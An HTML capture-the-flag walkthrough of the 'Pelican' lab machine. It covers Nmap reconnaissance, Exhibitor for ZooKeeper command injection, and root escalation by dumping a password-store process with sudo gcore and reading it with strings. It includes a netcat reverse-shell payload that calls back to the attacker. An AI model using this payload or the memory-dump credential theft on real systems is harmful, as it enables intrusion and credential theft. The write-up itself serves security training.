<!DOCTYPE html>
<html lang="en">
<body>
  <main>
    <h1>Pelican</h1>

    <h2>Reconnaissance</h2>
    <p>We start with an Nmap scan to identify the open ports and services running on the target.</p>
    <pre><code>nmap -p 22,139,445,631,2181,2222,8080,8081,46295 -sC -sV 192.168.154.98</code></pre>

    <p>The scan reveals several interesting services:</p>
    <ul>
      <li><strong>22/tcp and 2222/tcp:</strong> OpenSSH 7.9p1</li>
      <li><strong>139/tcp and 445/tcp:</strong> Samba</li>
      <li><strong>631/tcp:</strong> CUPS 2.2.10, with the HTTP <code>PUT</code> method reported as potentially risky</li>
      <li><strong>2181/tcp:</strong> Apache ZooKeeper 3.4.6</li>
      <li><strong>8080/tcp:</strong> Jetty</li>
      <li><strong>8081/tcp:</strong> nginx 1.14.2</li>
      <li><strong>46295/tcp:</strong> Java RMI</li>
    </ul>
    <p>The SMB scripts identify the host as <strong>PELICAN</strong>, running Samba on a Debian-based system. The ZooKeeper service and the web services are particularly interesting, so we investigate them next.</p>

    <h2>Web Enumeration</h2>
    <p>When we browse to the web service, we find an <strong>Exhibitor for ZooKeeper</strong> interface. Exhibitor is a web-based tool for managing ZooKeeper ensembles.</p>
    <div class="placeholder">Screenshot placeholder: Exhibitor for ZooKeeper web interface</div>
    <p>After researching the application and its version, we identify a remote command execution vulnerability. The relevant public proof of concept is available on <a href="https://www.exploit-db.com/exploits/48654" target="_blank" rel="noopener noreferrer">Exploit-DB (48654)</a>.</p>

    <h2>Gaining Initial Access</h2>
    <p>The vulnerability involves command injection through the <code>java.env</code> script used by the application. By supplying a command that starts a Netcat connection back to our machine, we can obtain a reverse shell.</p>
    <pre><code>$(/bin/nc -e /bin/sh &lt;KALI-IP&gt; &lt;LISTENER-PORT&gt; &amp;)</code></pre>
    <p>Before triggering the vulnerable functionality, we start a listener on our Kali machine using Penelope. Once the payload executes, we receive a connection from the target.</p>
    <div class="placeholder">Screenshot placeholder: Reverse shell received in Penelope</div>
    <p>We have gained an initial foothold as the user <strong>charles</strong>.</p>

    <h2>Privilege Escalation</h2>
    <p>Now that we have access to the machine, we check which commands the current user can execute with elevated privileges.</p>
    <pre><code>sudo -l</code></pre>
    <p>The output shows that <code>charles</code> can run <code>gcore</code> with <code>sudo</code>. The <code>gcore</code> utility creates a core dump of a running process. This can expose sensitive information held in that process's memory, including credentials.</p>

    <h3>Finding a Useful Process</h3>
    <p>We enumerate the running processes and look for one that may contain useful information.</p>
    <pre><code>ps aux</code></pre>
    <p>Among the running processes, we notice <code>/usr/bin/password-store</code>, with PID <code>490</code>. Since this process may handle stored passwords, its memory is worth examining.</p>

    <h3>Dumping the Process Memory</h3>
    <p>The general syntax for <code>gcore</code> is:</p>
    <pre><code>sudo gcore -a -o &lt;OUTPUT-PREFIX&gt; &lt;PID&gt;</code></pre>
    <p>We use it to create a core dump of the <code>password-store</code> process:</p>
    <pre><code>sudo gcore -a -o /usr/bin/password-store 490</code></pre>
    <p>This creates a dump file named <code>/usr/bin/password-store.490</code>. We initially try to inspect it with <code>cat</code>, but most of the output is binary data and is not human-readable.</p>
    <pre><code>cat /usr/bin/password-store.490</code></pre>
    <p>Instead, we use <code>strings</code>, which extracts printable character sequences from a binary file.</p>
    <pre><code>strings /usr/bin/password-store.490</code></pre>
    <p>Reviewing the extracted strings reveals a password belonging to the root account.</p>
    <div class="placeholder">Screenshot placeholder: Relevant strings output showing the recovered credential</div>

    <h2>Root Access</h2>
    <p>With the recovered password, we switch to the root account:</p>
    <pre><code>su - root</code></pre>
    <p>After entering the password, we successfully obtain a root shell and can retrieve the root flag.</p>
    <div class="placeholder">Screenshot placeholder: Root shell and root flag</div>

    <h2>Conclusion</h2>
    <p>Pelican demonstrates how an exposed application vulnerability can provide an initial foothold, and how an overly permissive <code>sudo</code> rule can lead to privilege escalation. In this case, permission to run <code>gcore</code> allowed us to dump a sensitive process's memory and recover credentials that enabled access to the root account.</p>
  </main>
</body>
</html>
